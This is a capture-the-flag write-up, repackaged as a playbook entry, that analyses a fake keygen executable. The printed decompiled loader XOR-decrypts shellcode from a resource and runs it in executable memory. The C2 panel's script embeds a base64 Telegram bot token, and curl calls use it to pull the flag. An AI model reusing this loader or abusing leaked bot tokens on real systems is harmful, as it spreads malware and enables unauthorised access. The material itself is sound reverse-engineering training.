# need for flags writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2B45D47EDA614DD6`
> Repository: ZeroDay-AGH/cyber-kampus-ctf-25-writeups
> Original path: need_for_flag/README.md
> Source: https://github.com/ZeroDay-AGH/cyber-kampus-ctf-25-writeups/blob/a16b35c70c9fa1661f2997019b57770b3cbf17f8/need_for_flag/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** Unknown
**Difficulty:** 

## Description

Load keygen.exe into IDA and locate function sub_1400015C0. This function performs shellcode execution: 1. Extracts shellcode from PE resources using FindResourceW (resource ID: 203, type: 10 = RC_DATA) 2. XORs the shellcode with key 0x5B 3. Allocates executable memory and runs the shellcode

## Concept

Load keygen.exe into IDA and locate function sub_1400015C0. This function performs shellcode execution: 1. Extracts shellcode from PE resources using FindResourceW (resource ID: 203, type: 10 = RC_DATA) 2. XORs the shellcode with key 0x5B 3. Allocates executable memory and runs the shellcode

## Objective

Reproduce the documented solution for need for flags writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Step 1: Analyze the Keygen
- Step 2: Extract and Decrypt Shellcode
- Step 3: Analyze Shellcode
- Step 3: Analyze Shellcode (command 2)

## Tools

curl, python, strings, ghidra

## Phases

### analysis: Step 1: Analyze the Keygen

Load keygen.exe into IDA and locate function sub_1400015C0. This function performs shellcode execution: 1. Extracts shellcode from PE resources using FindResourceW (resource ID: 203, type: 10 = RC_DATA) 2. XORs the shellcode with key 0x5B 3. Allocates executable memory and runs the shellcode

```c
void __fastcall sub_1400015C0(__int64 a1, int a2)
{
  unsigned int v2; // eax
  int v3; // [rsp+24h] [rbp-A4h]
  DWORD j; // [rsp+28h] [rbp-A0h]
  int i; // [rsp+2Ch] [rbp-9Ch]
  DWORD Size; // [rsp+30h] [rbp-98h]
  int Size_4; // [rsp+34h] [rbp-94h]
  _BYTE *Block; // [rsp+38h] [rbp-90h]
  HRSRC hResInfo; // [rsp+48h] [rbp-80h]
  HMODULE hModule; // [rsp+50h] [rbp-78h]
  void (*v11)(void); // [rsp+58h] [rbp-70h]
  HGLOBAL hResData; // [rsp+60h] [rbp-68h]
  _BYTE *v13; // [rsp+68h] [rbp-60h]
  LPVOID (__stdcall *VirtualAlloc)(LPVOID, SIZE_T, DWORD, DWORD); // [rsp+70h] [rbp-58h]
  FARPROC RtlMoveMemory; // [rsp+78h] [rbp-50h]
  char v16[40]; // [rsp+80h] [rbp-48h] BYREF

  if ( a1 && a2 >= 25 )
  {
    strcpy(v16, "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ");
    v3 = 0;
    v2 = time64(0LL);
    srand(v2);
    for ( i = 0; i  0 )
        *(_WORD *)(a1 + 2LL * v3++) = 45;
      for ( Size_4 = 0; Size_4 < 4; ++Size_4 )
        *(_WORD *)(a1 + 2LL * v3++) = v16[rand() % 36];
    }
    *(_WORD *)(a1 + 2LL * v3) = 0;
    hResInfo = FindResourceW(0LL, (LPCWSTR)0xCB, (LPCWSTR)0xA); // (1)
    if ( hResInfo )
    {
      Size = SizeofResource(0LL, hResInfo);
      hResData = LoadResource(0LL, hResInfo);
      if ( hResData )
      {
        v13 = LockResource(hResData);
        if ( v13 )
        {
          Block = malloc(Size);
          if ( Block )
          {
            for ( j = 0; j < Size; ++j )
              Block[j] = v13[j] ^ 0x5B; // (2)
            hModule = LoadLibraryA("kernel32.dll");
            if ( hModule
              && (VirtualAlloc = (LPVOID (__stdcall *)(LPVOID, SIZE_T, DWORD, DWORD))GetProcAddress(
                                                                                       hModule,
                                                                                       "VirtualAlloc"),
                  RtlMoveMemory = GetProcAddress(hModule, "RtlMoveMemory"),
                  VirtualAlloc)
              && RtlMoveMemory
              && (v11 = (void (*)(void))((__int64 (__fastcall *)(_QWORD, _QWORD, __int64, __int64))VirtualAlloc)(
                                          0LL,
                                          Size,
                                          12288LL,
                                          64LL)) != 0LL )
            {
              ((void (__fastcall *)(void (*)(void), _BYTE *, _QWORD))RtlMoveMemory)(v11, Block, Size); // (3)
              free(Block);
              v11();
            }
            else
            {
              free(Block);
            }
          }
        }
      }
    }
  }
}
```

### exploitation: Step 2: Extract and Decrypt Shellcode

Extract the resource using Resource Hacker, then decrypt it:

```bash
python3 -c "import sys; data = open('shellcode.xor.bin', 'rb').read(); xored = bytes([b ^ 0x5b for b in data]); open('shellcode.bin', 'wb').write(xored)"
```

### exploitation: Step 3: Analyze Shellcode

Convert shellcode to PE for analysis: Load the resulting PE in IDA/Ghidra. The shellcode uses stack-based strings - WCHAR strings contain null bytes (00) between characters: In the decompiled code, CHAR strings appear correctly but WCHAR arrays need manual type fixing. After correcting the types, the hardcoded C2 server address becomes visible.

```bash
sclauncher64.exe -pe -64 -o="shellcode.exe" -f="shellcode.bin"
```

### exploitation: Step 3: Analyze Shellcode (command 2)

Convert shellcode to PE for analysis: Load the resulting PE in IDA/Ghidra. The shellcode uses stack-based strings - WCHAR strings contain null bytes (00) between characters: In the decompiled code, CHAR strings appear correctly but WCHAR arrays need manual type fixing. After correcting the types, the hardcoded C2 server address becomes visible.

Documented artifact:
mov rax, 6C006C0064002Eh -> 0x2E646C6C (.dll)

### flag_recovery: Step 4: Retrieve the Flag from Telegram channel

Navigate to the C2 server address to find the PANDEMONIUM C2 panel. Inspect script.js - function f() calls the Telegram API with a base64-encoded bot token in enc_token: Initiate conversation with bot using curl request Or manually, by first checking the bot handle and then sending the /start message from GUI. To get our own chat id send message /start to @raw_info_bot. The response should look like this: Chat ID: XXXXXXXXXX First Name: your_name Last Name: your_last_name User Name: your_usernam

```js
function f(oferkfer) {
    const channel_id = [REDACTED];
    var enc_token = "ODI2ODkyNTA5ODpBQUhDMUFxZ2x2b1A5WV9jSEZTczdUYmNmLTlzeXZHSk5paw==";

    var decrypted = atob(enc_token);
    
    var HOST = "https://api.telegram.org/bot" + decrypted;
    var xhr = new XMLHttpRequest();
    xhr.onreadystatechange = function () {
        if (xhr.readyState == XMLHttpRequest.DONE) {
            const resp = JSON.parse(xhr.responseText);
            const link = resp.result.text;
        }
    };

    xhr.open("GET", HOST + "/" + "forwardMessage?chat_id=" + icd + "&from_chat_id=" + channel_id + "&message_id=1");
    xhr.send(null);
}
```

### flag_recovery: Step 4: Retrieve the Flag from Telegram channel (command 2)

Navigate to the C2 server address to find the PANDEMONIUM C2 panel. Inspect script.js - function f() calls the Telegram API with a base64-encoded bot token in enc_token: Initiate conversation with bot using curl request Or manually, by first checking the bot handle and then sending the /start message from GUI. To get our own chat id send message /start to @raw_info_bot. The response should look like this: Chat ID: XXXXXXXXXX First Name: your_name Last Name: your_last_name User Name: your_usernam

```bash
curl https://api.telegram.org/bot[TOKEN]/sendMessage?text=/start&chat_id=[YOUR_CHAT_ID]
```

### flag_recovery: Step 4: Retrieve the Flag from Telegram channel (command 3)

Navigate to the C2 server address to find the PANDEMONIUM C2 panel. Inspect script.js - function f() calls the Telegram API with a base64-encoded bot token in enc_token: Initiate conversation with bot using curl request Or manually, by first checking the bot handle and then sending the /start message from GUI. To get our own chat id send message /start to @raw_info_bot. The response should look like this: Chat ID: XXXXXXXXXX First Name: your_name Last Name: your_last_name User Name: your_usernam

```bash
curl https://api.telegram.org/bot[TOKEN]/getMe
```

## Source

- Repository: `ZeroDay-AGH/cyber-kampus-ctf-25-writeups`
- Path: `need_for_flag/README.md`
- Commit: `a16b35c70c9fa1661f2997019b57770b3cbf17f8`
- URL: https://github.com/ZeroDay-AGH/cyber-kampus-ctf-25-writeups/blob/a16b35c70c9fa1661f2997019b57770b3cbf17f8/need_for_flag/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
